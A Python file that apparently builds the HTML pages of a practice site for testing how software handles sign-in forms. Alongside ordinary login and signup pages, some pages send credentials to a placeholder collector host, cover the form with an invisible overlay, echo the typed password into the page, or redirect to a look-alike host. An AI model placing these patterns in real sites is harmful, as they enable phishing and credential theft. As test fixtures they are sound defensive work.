"""The practice site's pages (static HTML). `@FRAME@`, `@COLLECT@` and `@LOOKALIKE@` are replaced with the made-up host names by server.py.
Every page is served on every host, so the look-alike hosts show the same sign-in box as the real one."""
from __future__ import annotations


def _page(title: str, body: str, head: str = "") -> str:
    return (f"<!doctype html><html><head><meta charset=\"utf-8\"><title>{title}</title>{head}</head><body>"
            f"<h1>{title}</h1>{body}</body></html>")


USER = '<input type="text" name="username" autocomplete="username" placeholder="Username">'
PW = '<input type="password" name="password" autocomplete="current-password" placeholder="Password">'


def _form(action: str = "/login", method: str = "post", extra: str = "", button: str = '<button type="submit">Sign in</button>') -> str:
    return f'<form method="{method}" action="{action}">{USER}{PW}{extra}{button}</form>'


PAGES: dict[str, str] = {
    "/login": _page("Sign in", _form()),
    "/get": _page("Sign in (GET)", _form(method="get")),
    "/step1": _page("Step 1", '<form method="post" action="/step1" novalidate><input type="email" name="username" autocomplete="username" placeholder="Email">'
                              '<button type="submit">Next</button></form>'),
    "/totp": _page("Enter your code", '<form method="post" action="/totp"><input type="text" name="otp" autocomplete="one-time-code" placeholder="Code">'
                                      '<button type="submit">Verify</button></form>'),
    "/signup": _page("Create account", '<form method="post" action="/signup">' + USER +
                     '<input type="password" name="new1" autocomplete="new-password"><input type="password" name="new2" autocomplete="new-password">'
                     '<button type="submit">Create</button></form>'),
    "/change": _page("Change password", '<form method="post" action="/change">' + PW +
                     '<input type="password" name="new1" autocomplete="new-password"><input type="password" name="new2" autocomplete="new-password">'
                     '<button type="submit">Change</button></form>'),
    "/frame": _page("Sign in inside a frame", '<iframe src="https://@FRAME@/login" width="420" height="260" title="sign-in frame"></iframe>'),
    "/crosssite": _page("Sign in (posts elsewhere)", _form(action="https://@COLLECT@/collect")),
    "/formaction": _page("Sign in (button posts elsewhere)",
                         _form(button='<button type="submit" formaction="https://@COLLECT@/collect">Sign in</button>')),
    "/overlay": _page("Sign in (covered)", _form() +
                      '<div id="cover" style="position:fixed;left:0;top:0;width:100%;height:100%;background:rgba(0,0,0,0);z-index:99"></div>'),
    "/noform": _page("Sign in (no form)", USER + PW + '<button type="button">Sign in</button>'),
    "/toggle": _page("Sign in (show password)", _form(extra='<button type="button" id="show" onclick="var p=document.querySelector(\'input[name=password]\');'
                                                          'p.type=(p.type===\'password\'?\'text\':\'password\')">Show</button>')),
    "/echoform": _page("Sign in (echo)", _form(action="/echo")),
    "/leak": _page("Sign in (leak net)", _form() + '<div id="leak"></div>',
                   head='<script>addEventListener("DOMContentLoaded",function(){var p=document.querySelector("input[type=password]");'
                        'p.addEventListener("input",function(){document.getElementById("leak").textContent="you typed: "+p.value;});});</script>'),
    "/redirect": _page("Sign in (moves)", _form(),
                       head='<script>setTimeout(function(){location.href="https://@LOOKALIKE@/login";},700);</script>'),
    "/signedin": _page("Signed in", '<p id="welcome">Welcome back.</p><form method="post" action="/delete"><button type="submit">Delete account</button></form>'
                                    '<p><a href="/files/report.txt" download>Download report</a></p>'),
}
